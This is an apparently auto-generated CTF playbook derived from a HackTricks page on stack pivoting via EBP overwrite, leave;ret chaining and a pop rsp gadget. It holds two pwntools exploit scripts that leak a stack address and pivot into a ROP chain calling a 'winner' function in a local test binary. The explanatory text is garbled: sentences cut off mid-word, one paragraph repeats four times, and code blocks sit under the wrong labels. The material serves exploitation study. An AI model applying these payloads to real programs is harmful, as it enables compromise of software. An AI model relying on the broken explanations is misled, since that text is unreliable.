# Stack Pivoting - EBP2Ret - EBP chaining

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FF9E17309F838702`
> Repository: shishirsub10/hacktricks
> Original path: binary-exploitation/stack-overflow/stack-pivoting-ebp2ret-ebp-chaining.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/stack-pivoting-ebp2ret-ebp-chaining.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

This technique exploits the ability to manipulate the Base Pointer (EBP) to chain the execution of multiple functions through careful use of the EBP register and the leave; ret instruction sequence. As a reminder, leave basically means: And as the EBP is in the stack before the EIP it's possible to control it controlling the stack.

## Concept

This technique exploits the ability to manipulate the Base Pointer (EBP) to chain the execution of multiple functions through careful use of the EBP register and the leave; ret instruction sequence. As a reminder, leave basically means: And as the EBP is in the stack before the EIP it's possible to control it controlling the stack.

## Objective

Reproduce the documented solution for Stack Pivoting - EBP2Ret - EBP chaining and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- EBP Chaining
- EBP might not be used
- EBP might not be used (command 2)
- EBP is useless
- EBP is useless (command 2)

## Tools

python, pwntools

## Phases

### analysis: Basic Information

This technique exploits the ability to manipulate the Base Pointer (EBP) to chain the execution of multiple functions through careful use of the EBP register and the leave; ret instruction sequence. As a reminder, leave basically means: And as the EBP is in the stack before the EIP it's possible to control it controlling the stack.

**Expected:** mov       ebp, esp
pop       ebp
ret

### analysis: **EBP Chaining**

Therefore, putting a controlled address in the EBP entry of the stack and an address to leave; ret in EIP, it's possible to move the ESP to the controlled EBP address from the stack. Now, the ESP is controlled pointing to a desired address and the next instruction to execute is a RET. To abuse this, it's possible to place in the controlled ESP place this: &(next fake EBP) -> Load the new EBP because of pop ebp from the leave instruction system() -> Called by ret &(leave;ret) -> Called after syst

```python
from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

p.recvuntil('to: ')
buffer = int(p.recvline(), 16)
log.success(f'Buffer: {hex(buffer)}')

LEAVE_RET = 0x40117c
POP_RDI = 0x40122b
POP_RSI_R15 = 0x401229

payload = flat(
    0x0,               # rbp (could be the address of anoter fake RBP)
    POP_RDI,
    0xdeadbeef,
    POP_RSI_R15,
    0xdeadc0de,
    0x0,
    elf.sym['winner']
)

payload = payload.ljust(96, b'A')     # pad to 96 (just get to RBP)

payload += flat(
    buffer,         # Load leak address in RBP
    LEAVE_RET       # Use leave ro move RSP to the user ROP chain and ret to execute it
)

pause()
p.sendline(payload)
print(p.recvline())
```

### analysis: EBP might not be used

As explained in this post, if a binary is compiled with some optimizations, the EBP never gets to control ESP, therefore, any exploit working by controlling EBP sill basically fail because it doesn't have ay real effect.\ This is because the prologue and epilogue changes if the binary is optimized. Not optimized: Optimized:

```bash
push   %ebp         # save ebp
mov    %esp,%ebp    # set new ebp
sub    $0x100,%esp  # increase stack size
.
.
.
leave               # restore ebp (leave == mov %ebp, %esp; pop %ebp)
ret                 # return
```

**Fallback:** if a binary is compiled with some optimizations, the EBP never gets to control ESP, therefore, any exploit working by controlling EBP sill basically fail because it doesn't have ay real effect.

### analysis: EBP might not be used (command 2)

As explained in this post, if a binary is compiled with some optimizations, the EBP never gets to control ESP, therefore, any exploit working by controlling EBP sill basically fail because it doesn't have ay real effect.\ This is because the prologue and epilogue changes if the binary is optimized. Not optimized: Optimized:

```bash
push   %ebx         # save ebx
sub    $0x100,%esp  # increase stack size
.
.
.
add    $0x10c,%esp  # reduce stack size
pop    %ebx         # restore ebx
ret                 # return
```

**Fallback:** if a binary is compiled with some optimizations, the EBP never gets to control ESP, therefore, any exploit working by controlling EBP sill basically fail because it doesn't have ay real effect.

### analysis: **`pop rsp`** gadget

In this page you can find an example using this technique. For this challenge it was needed to call a function with 2 specific arguments, and there was a pop rsp gadget and there is a leak from the stack:

```python
# Code from https://ir0nstone.gitbook.io/notes/types/stack/stack-pivoting/exploitation/pop-rsp
# This version has added comments

from pwn import *

elf = context.binary = ELF('./vuln')
p = process()

p.recvuntil('to: ')
buffer = int(p.recvline(), 16) # Leak from the stack indicating where is the input of the user
log.success(f'Buffer: {hex(buffer)}')

POP_CHAIN = 0x401225       # pop all of: RSP, R13, R14, R15, ret
POP_RDI = 0x40122b
POP_RSI_R15 = 0x401229     # pop RSI and R15

# The payload starts
payload = flat(
    0,                 # r13
    0,                 # r14
    0,                 # r15
    POP_RDI,
    0xdeadbeef,
    POP_RSI_R15,
    0xdeadc0de,
    0x0,               # r15
    elf.sym['winner']
)

payload = payload.ljust(104, b'A')     # pad to 104

# Start popping RSP, this moves the stack to the leaked address and 
# continues the ROP chain in the prepared payload
payload += flat(
    POP_CHAIN,
    buffer             # rsp
)

pause()
p.sendline(payload)
print(p.recvline())
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `binary-exploitation/stack-overflow/stack-pivoting-ebp2ret-ebp-chaining.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/binary-exploitation/stack-overflow/stack-pivoting-ebp2ret-ebp-chaining.md
- Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/reversing-and-exploiting/linux-exploiting-basic-esp/stack-overflow/stack-pivoting-ebp2ret-ebp-chaining.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
